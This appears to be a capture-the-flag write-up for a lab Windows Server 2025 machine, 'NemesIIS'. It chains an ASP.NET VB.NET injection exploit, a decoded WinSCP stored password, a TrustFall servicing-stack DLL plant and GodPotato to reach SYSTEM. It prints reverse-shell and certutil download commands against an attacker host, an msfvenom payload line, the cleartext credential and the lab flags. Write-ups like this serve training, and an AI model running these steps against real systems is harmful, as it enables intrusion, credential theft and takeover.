# NemesIIS Writeup

## Machine Information

| Machine | NemesIIS |
|---|---|
| OS | Windows Server 2025 Datacenter (Server Core) |
| Difficulty | Medium |
| Target | 10.129.89.201 (`dc.darktrust.htb`) |

> [!Note]
> NemesIIS starts with a bare Windows Server 2025 target exposing only IIS over HTTPS and RDP, and I got my initial shell as `darktrust\svc_web` by exploiting CVE-2026-142748 in ASP.NET through a smuggled VB.NET `#ExternalSource` path traversal into a WinSxS `default.aspx` page that reflectively loads a second-stage assembly and connects back to me, then found a stored WinSCP session in `C:\Program Files\WinSCP\WinSCP.ini` whose obfuscated password I decrypted to log in over RDP as `sarah`, abused CVE-2026-88235 (TrustFall) by making the TrustedInstaller CBS servicing stack copy my payload DLL into `C:\Windows\System32\wbem\tzres.dll` so it executed as `NETWORK SERVICE`, and finally used GodPotato to impersonate a SYSTEM token through DCOM token impersonation and read the root flag.

> [!Note]
> uhhhh.. just enjoyy
---

## Enumeration

### Nmap

I started with a service scan against the target at `10.129.89.201`.

```bash
nmap -sV -sC 10.129.89.201
```

```
PORT     STATE SERVICE       VERSION
443/tcp  open  ssl/http      Microsoft IIS httpd 10.0
3389/tcp open  ms-wbt-server Microsoft Terminal Services
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

Only two ports answered. Port 443 ran Microsoft IIS 10.0 and port 3389 was RDP, so my realistic entry point was the web application.

### Web Enumeration

I checked the HTTPS headers with curl to fingerprint the stack behind IIS.

```bash
curl -Ik https://10.129.89.201:443
```

```
HTTP/2 200
cache-control: private
content-length: 10647
content-type: text/html; charset=utf-8
server: Microsoft-IIS/10.0
x-aspnet-version: 4.0.30319
x-powered-by: ASP.NET
date: Mon, 14 Dec 2026 06:35:33 GMT
```

![IIS 10.0 and ASP.NET version headers from curl](./images/curl.png)

The `x-aspnet-version` and `x-powered-by` headers confirmed a classic ASP.NET application hosted on IIS 10.0, which pointed me straight at the ASP.NET request handling layer instead of generic web content enumeration.

---

## Initial Foothold

### CVE-2026-142748, VB.NET `#ExternalSource` Smuggling Into WinSxS

The exploit script provided for this machine, `exploit.py`, targets CVE-2026-142748 and is not a generic webshell uploader. Reading it before running it mattered, because the whole attack lives inside how IIS and the ASP.NET VB.NET compiler each parse the same URL differently.

The script builds a first URL segment out of VB.NET source lines joined by a URL-encoded U+2028 LINE SEPARATOR (`%E2%80%A8`), followed by a smuggled colon, eight repetitions of `/...` traversal, and finally a path into a WinSxS directory holding `default.aspx`, specifically the `x86_netfx4-aspnet_webadmin` or `amd64_netfx4-aspnet_webadmin` folders for the in-box .NET Framework 4.8.1 on Windows Server 2025. The traversal continues with `/..?` and fourteen `\..` segments, and a random nonce in a trailing VB comment forces each request to compile a fresh page.

The smuggled characters are the interesting part. U+2028 terminates the `#ExternalSource` line directive in VB.NET source, so to the compiler those bytes end the line and whatever follows is treated as new VB.NET code. The curly quotes U+201C and U+201D are legal characters in a URL file name as far as IIS is concerned, but the VB.NET compiler reads them as string literal delimiters. By closing the external source string early and injecting `#If P=0`, `End Sub`, and a `Shared x=` field whose initializer calls `Assembly.Load` on bytes downloaded from my callback server via `WebClient.DownloadData`, the script gets arbitrary code running inside the IIS worker process the moment the page class is first used, with no file written to disk and no PowerShell involved. ASP.NET then throws its expected error about the leading `..` in the path and answers `500 Internal Server Error`, but by that point the constructor has already run and the loaded second stage has connected back to my shell listener.

I checked the script usage first so I knew exactly which addresses it expected.

```bash
python3 exploit.py -h
```

```
usage: exploit.py [-h] --target TARGET --callback CALLBACK --shell SHELL [--winsxs WINSXS] [--run RUN] [--wait WAIT] [--bind BIND] [--timeout TIMEOUT]
                  [--name-wait NAME_WAIT] [--insecure] [--any-address] [--any-peer] [--dry-run]
CVE-2026-142748 (NemesIIS) reverse shell for the HTB lab machine. Serves the second stage, listens for the shell, sends the request. Authorised testing only.
```

With the callback serving the second stage on port 8000 and the shell listener on port 9999, I fired the exploit against the HTTPS site and skipped TLS verification since the lab certificate was self-signed.

```bash
python3 exploit.py --target https://10.129.89.201 --callback 10.10.15.222:8000 --shell 10.10.15.222:9999 --insecure
```

```
[*] second stage on port 8000, shell listener on port 9999
[*] second stage fetched by 10.129.89.201
[*] request answered: 500 Internal Server Error
[*] shell connected from 10.129.89.201
[*] shell is up: type commands, exit-shell to close
```

The `500` in that output was expected and not a failure, because ASP.NET raises it after the injected field initializer has already executed. The second stage had been fetched by the target and a shell connected back from `10.129.89.201`, which proved the injected assembly was running.

![Reverse shell connected as svc_web after CVE-2026-142748](./images/user.png)

I confirmed the identity behind the shell right away.

```
C:\>whoami
darktrust\svc_web
```

I had code execution as the IIS service account `svc_web` in the `darktrust` domain, with no file dropped on the machine at any point. My next move was the usual one, checking whether the user flag lived in this account's profile.

```
C:\>cd Users\svc_web\Desktop
C:\Users\svc_web\Desktop>type user.txt
6e91abaca689c02b1387280f6dff28b1
```

Browsing `C:\Program Files` showed a `WinSCP` folder holding a `WinSCP.ini` file modified at machine setup time, which looked far more interesting than the rest of the stock software.

---

## Privilege Escalation

### Stored WinSCP Session Leaks Sarah's Password

I read the WinSCP configuration inside the service shell.

```
C:\Program Files\WinSCP>type WinSCP.ini
[Configuration]
JumpList=sarah@dc.darktrust.htb

[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53
```

![WinSCP.ini stored session for sarah with encoded password](./images/sarah.png)

That `.ini` contained a saved WinSCP session for user `sarah` against host `dc.darktrust.htb`, which from the RDP banner matched this same machine. WinSCP does not store that password in plaintext, it stores an obfuscated encoding meant only to stop shoulder surfing, so the long hex-looking string was not yet a usable credential by itself. I needed a decryptor.

I served the decryptor from my own machine with a throwaway HTTP server and pulled it down with the built-in `certutil` download trick, which works well from a bare cmd shell.

```bash
python3 -m http.server 8989
```

```
C:\Users\svc_web\Downloads>certutil -f -urlcache http://10.10.15.222:8989/winscppasswd.exe winscppasswd.exe
****  Online  ****
CertUtil: -URLCache command completed successfully.
```

I ran the decryptor with the host, username, and encoded password from the `.ini` file.

```
C:\Users\svc_web\Downloads>.\winscppasswd.exe dc.darktrust.htb sarah A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53
eHZGymcLkQnN7!
```

The obfuscated blob decoded to a real password, `eHZGymcLkQnN7!`. An encoded secret on disk is only valuable once it actually authenticates, so before trying an interactive session I validated it against RDP. For the hostname to resolve to the target, I added `dc.darktrust.htb` pointing at `10.129.89.201` in my local `/etc/hosts`, since WinSCP, nxc, and FreeRDP all needed to reach the same machine by the name stored in that session.

```bash
nxc rdp dc.darktrust.htb -u sarah -p 'eHZGymcLkQnN7!'
```

```
RDP           10.129.89.201   3389   DARKTRUST        [*] Windows 11 / Server 2025 Build 26100 (name:DARKTRUST) (domain:DarkTrust) (nla:False)
RDP           10.129.89.201   3389   DARKTRUST        [+] DarkTrust\sarah:eHZGymcLkQnN7! (Pwn3d!)
```

![nxc RDP validation of sarah credentials showing Pwn3d](./images/nxc_rdp.png)

The `(Pwn3d!)` verdict proved the decrypted password was live, so I opened a real RDP session as `sarah` with FreeRDP.

```bash
xfreerdp3 /u:sarah /p:eHZGymcLkQnN7! /v:10.129.89.201
```

![FreeRDP session as sarah showing limited privileges](./images/rdp.png)

Inside that session, my first recon was checking what `sarah` could actually do, and the answer was not much, since `whoami /priv` showed only `SeChangeNotifyPrivilege` enabled. That ruled out the lazy token impersonation shortcuts and meant I needed a proper local privilege escalation for this build.
Before hunting for one, I pinned down the exact OS version so I knew which exploits were even in scope.

```powershell
Get-ComputerInfo | Select-Object WindowsProductName, OsVersion, OsBuildNumber, @{N='UBR';E={(Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').UBR}}
```

```
WindowsProductName             OsVersion  OsBuildNumber   UBR
------------------             ---------  -------------   ---
Windows Server 2025 Datacenter 10.0.26100 26100         33296
```

![Get-ComputerInfo showing Windows Server 2025 build 26100.33296](./images/clear_info.png)

![Full Get-ComputerInfo output confirming Server Core installation](./images/commputerinfo.png)

The box was Windows Server 2025 Datacenter on Server Core, build `10.0.26100.33296`. The plain `ver` command in cmd.exe prints that same build in one line, which is the shortcut I would reach for first next time instead of the full PowerShell cmdlet.

### CVE-2026-88235 TrustFall, Copying a DLL as SYSTEM

A Server 2025 build at UBR 33296 lined up with CVE-2026-88235, tracked by Microsoft as TrustFall, a flaw in how the Windows servicing stack handles its external transformer executor. I cloned the public research repository for it.

```bash
git clone https://github.com/crisprss/CVE-2026-88235 && cd CVE-2026-88235/src
x86_64-w64-mingw32-gcc -o poc.exe poc.c -lole32 -luuid -municode
```

Understanding why this works was worth more than just copying the commands, so I worked through the mechanism before firing it. Windows servicing, meaning updates, optional components, and driver rollbacks, runs inside `TrustedInstaller.exe` and its worker `TiWorker.exe` as LocalSystem, because replacing files under `System32` and `WinSxS` demands exactly those rights. To support offline image servicing, CBS exposes a COM class for Component Based Servicing sessions that is hosted by `TrustedInstaller.exe` itself, and critically its access control grants the `INTERACTIVE` group both execute and local activation rights, so any logged-in user such as `sarah` can activate it without being an administrator.

The entry point is `CreateExternalTransformerExecutor` on the `ICbsSession10` interface, which hands back an executor object implemented by `wcp.dll`, the internal execution layer of the servicing stack. That executor was designed for trusted tools like DISM and Windows Update, but the class never verifies who is calling it. Its `Initialize` method accepts a fully caller-supplied offline environment, meaning a reference image hive, a file storage root, and a rollback hive, and validates only that the hives load, never that their contents are genuine. Then `Install` parses a caller-supplied XML manifest with no signature check, no source check, and no directory restriction, where fields like the plugin name and `SourcePath`, `DestinationPath`, and `DestinationName` are all attacker controlled. A manifest field called `SettingsVersion` decides which way the transform runs, and setting it higher than the current servicing version forces the legally named forward install path. Finally `Commit` dispatches the manifest to the named transformer plugin inside `TiWorker.exe` running as LocalSystem, and the `CopyData` plugin simply copies the file I named to the destination I named. That combination is an authorization failure end to end, and it gives a low-privileged user arbitrary file copy as SYSTEM with a single manifest.

The PoC turns that primitive into three operations, `copy`, `move`, and `cleanup`, and `copy` was all I needed, since it lets me plant a DLL at an arbitrary path as LocalSystem. My plan was to build a reverse shell DLL, have TrustFall copy it into `C:\Windows\System32\wbem\tzres.dll`, and let the servicing stack's own write do the privilege boundary crossing for me.

I built the payload DLL with msfvenom and started a listener for it on port 9001.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.15.222 LPORT=9001 -f dll -o tzres.dll
```

```
Payload size: 460 bytes
Final size of dll file: 9216 bytes
Saved as: tzres.dll
```

I then transferred both the exploit binary and the payload DLL into `sarah`'s Downloads folder over my HTTP server on port 8989.

```
C:\Users\sarah\Downloads>certutil.exe -f -urlcache http://10.10.15.222:8989/poc.exe poc.exe
****  Online  ****
CertUtil: -URLCache command completed successfully.
C:\Users\sarah\Downloads>certutil.exe -f -urlcache http://10.10.15.222:8989/tzres.dll tzres.dll
****  Online  ****
CertUtil: -URLCache command completed successfully.
```

![poc.exe and tzres.dll downloaded into sarah Downloads folder](./images/exploit.png)

With both files in place, I ran the TrustFall copy operation to plant the payload inside the WMI directory under System32.

```
C:\Users\sarah\Downloads>poc.exe copy --src tzres.dll --dst C:\Windows\System32\wbem\tzres.dll
```

```
operation:   copy
type:        File
src:         C:\Users\sarah\Downloads\tzres.dll
dst:         C:\Windows\System32\wbem
name:        tzres.dll
CoCreateInstance(ICbsSession9)     0x00000000
ICbsSession9::Initialize           0x00000000
CreateExternalTransformerExecutor  0x00000000
Executor::Initialize               0x00000000
Executor::Install                  0x00000000
Executor::Commit                   0x00000000
[*] COPY DATA SUCCESS
target-exists: yes
```

![CVE-2026-88235 poc copy success planting tzres.dll in System32 wbem](./images/fire_exloit.png)

Every stage of the COM pipeline returned `0x00000000` and the operation ended with `COPY DATA SUCCESS`, with `target-exists: yes` confirming my DLL was now sitting at `C:\Windows\System32\wbem\tzres.dll`, placed there by LocalSystem. Right after the copy, running `systeminfo` in the same session failed while loading timezone information with `ERROR: The remote procedure call failed`, which is consistent with the timezone path now resolving to my planted `tzres.dll` under `System32\wbem` instead of the legitimate resource, and moments later my listener on port 9001 caught a connection back from the target.

```bash
nc -nvlp 9001
```

```
Listening on 0.0.0.0 9001
Connection received on 10.129.89.201 58113
Microsoft Windows [Version 10.0.26100.33296]
```

Checking the new shell's identity showed it was not SYSTEM itself, but something almost as useful for the next step.

```
C:\Windows\System32>whoami
nt authority\network service

C:\Windows\System32>whoami /priv
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
```

The shell ran as `nt authority\network service` with `SeImpersonatePrivilege` enabled, which is the classic precondition for a Potato-style token impersonation attack. TrustFall had gotten me arbitrary file write as LocalSystem, and the planted DLL had converted that into code execution as NETWORK SERVICE, but SYSTEM itself still required one more impersonation.

---

## Root

### GodPotato to SYSTEM

With `SeImpersonatePrivilege` enabled, token impersonation was the obvious finishing move. I downloaded GodPotato to `C:\ProgramData` renamed as `gp.exe` and asked it to run one command, reading the Administrator's root flag with the stolen token instead of bothering with an interactive SYSTEM shell.

```
C:\ProgramData>certutil.exe -f -urlcache http://10.10.15.222:8000/GodPotato-NET4.exe gp.exe
****  Online  ****
CertUtil: -URLCache command completed successfully.
```

GodPotato works by abusing DCOM and RPC named pipe reflection from a low-privileged context that holds `SeImpersonatePrivilege`. It sets up a pipe server, triggers RPCSS to marshal a DCOM object over to it, impersonates the connecting client, then searches running processes for a SYSTEM token and creates a new process with that token. From `NETWORK SERVICE` that is enough to step straight up to SYSTEM.

```powershell
.\gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt"
```

```
[*] Trigger RPCSS
[*] CreateNamedPipe \\.\pipe\3e039cf4-fdb8-4e86-bdc6-7d8e0fd20e8c\pipe\epmapper
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] Start Search System Token
[*] PID : 476 Token:0x488  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 3876
4db9218172cccd5f320a8f3dab67baba
```

![GodPotato impersonating SYSTEM token to read root flag](./images/root.png)

GodPotato found a live SYSTEM token, impersonated it, and spawned the `type` command with that identity, printing the root flag `4db9218172cccd5f320a8f3dab67baba`. That was the end of the chain, from unauthenticated IIS all the way to SYSTEM in three privilege boundaries, each one crossed with a different primitive.

---

## Lessons Learned

- **Parser differentials are real footholds.** IIS treated the curly quotes and U+2028 separator as harmless file name characters while the VB.NET compiler treated them as string delimiters and a line terminator, and exploiting that disagreement turned a URL path into code execution inside the worker process.
- **Obfuscated is not encrypted.** WinSCP's stored password encoding was never meant to protect against anyone with read access to the `.ini`, so a single config file in a world-readable folder handed me a valid domain credential.
- **Servicing interfaces are privilege boundaries too.** CVE-2026-88235 showed that Microsoft's own update machinery will happily act as LocalSystem for any interactive user who asks nicely through CBS, because `CreateExternalTransformerExecutor` never checks whether the caller is a trusted servicing tool.
- **One privilege primitive rarely finishes the job.** TrustFall got me a file copy as SYSTEM and code execution as NETWORK SERVICE, and GodPotato's token impersonation was still needed on top of its `SeImpersonatePrivilege` to actually reach SYSTEM.
- **Version first, exploit second.** Pinning the exact build, Server 2025 build 26100 UBR 33296, before choosing a local escalation saved me from wasting time on paths that `sarah`'s near-empty privilege set had already ruled out.

---

## Tools & References

| Tool | Purpose |
|---|---|
| nmap | Port and service enumeration |
| curl | HTTPS header fingerprinting of the IIS and ASP.NET stack |
| exploit.py | CVE-2026-142748 VB.NET injection delivering a reflective second-stage shell |
| certutil | Downloading tools and payloads from the bare cmd shell |
| winscppasswd.exe | Decoding the obfuscated WinSCP stored session password |
| nxc | Validating decrypted RDP credentials |
| xfreerdp3 | Interactive RDP session as sarah |
| mingw gcc | Compiling the CVE-2026-88235 PoC |
| msfvenom | Generating the reverse shell DLL payload planted by TrustFall |
| poc.exe | CVE-2026-88235 TrustFall copy operation through the CBS servicing stack |
| nc | Catching the reverse shell from the planted DLL |
| GodPotato | SYSTEM token impersonation from NETWORK SERVICE |
| python http.server | Serving transfer files to the target |

**References:**
- https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-88235
- https://github.com/crisprss/CVE-2026-88235
- https://github.com/dinosn/CVE-2026-142748-htb-lab
- https://github.com/anoopengineer/winscppasswd
